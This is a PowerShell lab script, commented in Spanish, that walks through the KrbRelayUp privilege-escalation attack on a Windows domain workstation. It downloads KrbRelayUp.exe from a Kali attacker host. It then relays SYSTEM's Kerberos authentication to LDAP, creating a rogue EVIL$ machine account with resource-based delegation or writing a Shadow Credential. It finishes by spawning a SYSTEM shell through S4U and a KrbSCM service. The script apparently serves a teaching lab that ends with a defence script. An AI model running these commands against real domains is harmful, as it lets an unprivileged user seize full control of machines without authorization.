# run-attack.ps1  (WS01, como empleado1, en la CONSOLA) -- pasos C, D y E (o J) de KrbRelayUp.
param([Parameter(Mandatory=$true)][string]$Kali,      # IP de Kali, que sirve KrbRelayUp.exe por HTTP
      [switch]$ShadowCred)                            # paso J: cuota a 0, firma LDAP en Ninguno
# --- comun a los scripts de PowerShell: ensena cada comando antes de ejecutarlo ---
function Paso([string]$Letra, [string]$Que, [scriptblock]$Cmd) {
    Write-Host "`n[$Letra] $Que" -ForegroundColor Cyan
    Write-Host ("    PS> " + $Cmd.ToString().Trim()) -ForegroundColor Gray
    $r = Read-Host "    Intro para ejecutarlo, s para saltarlo"
    if ($r -ne 's') { & $Cmd }
}
Set-Location $env:USERPROFILE
Paso 'C' 'Traer KrbRelayUp desde Kali y comprobar que no somos administradores' {
    Invoke-WebRequest "http://$Kali/KrbRelayUp.exe" -OutFile kru.exe
    whoami /groups | findstr /i Administradores
}
if (-not $ShadowCred) {
    Paso 'D' 'Fase 1: relay de la autenticacion Kerberos de SYSTEM a LDAP; crea EVIL$ y le da RBCD sobre WS01' {
        .\kru.exe relay -d corp.local -dc dc01.corp.local -c -cn 'EVIL$' -cp 'Evil2026!'
    }
    Paso 'E' 'Fase 2: S4U como Administrador y servicio KrbSCM -> consola de SYSTEM' {
        .\kru.exe spawn -d corp.local -dc dc01.corp.local -cn 'EVIL$' -cp 'Evil2026!' -i Administrador
    }
} else {
    Paso 'J1' 'Relay a LDAP escribiendo una Shadow Credential en WS01$ (no necesita crear equipos)' {
        .\kru.exe relay -d corp.local -dc dc01.corp.local -m shadowcred -f
    }
    $ce  = Read-Host '    Valor de -ce que ha dado la herramienta'
    $cep = Read-Host '    Valor de -cep'
    Paso 'J2' 'PKINIT con el certificado, S4U como Administrador y servicio KrbSCM' {
        .\kru.exe spawn -m shadowcred -d corp.local -dc dc01.corp.local -ce $ce -cep $cep
    }
}
Write-Host "`n[i] En la consola nueva: whoami -> nt authority\system. Despues: defensa.ps1 en DC01." -ForegroundColor Yellow
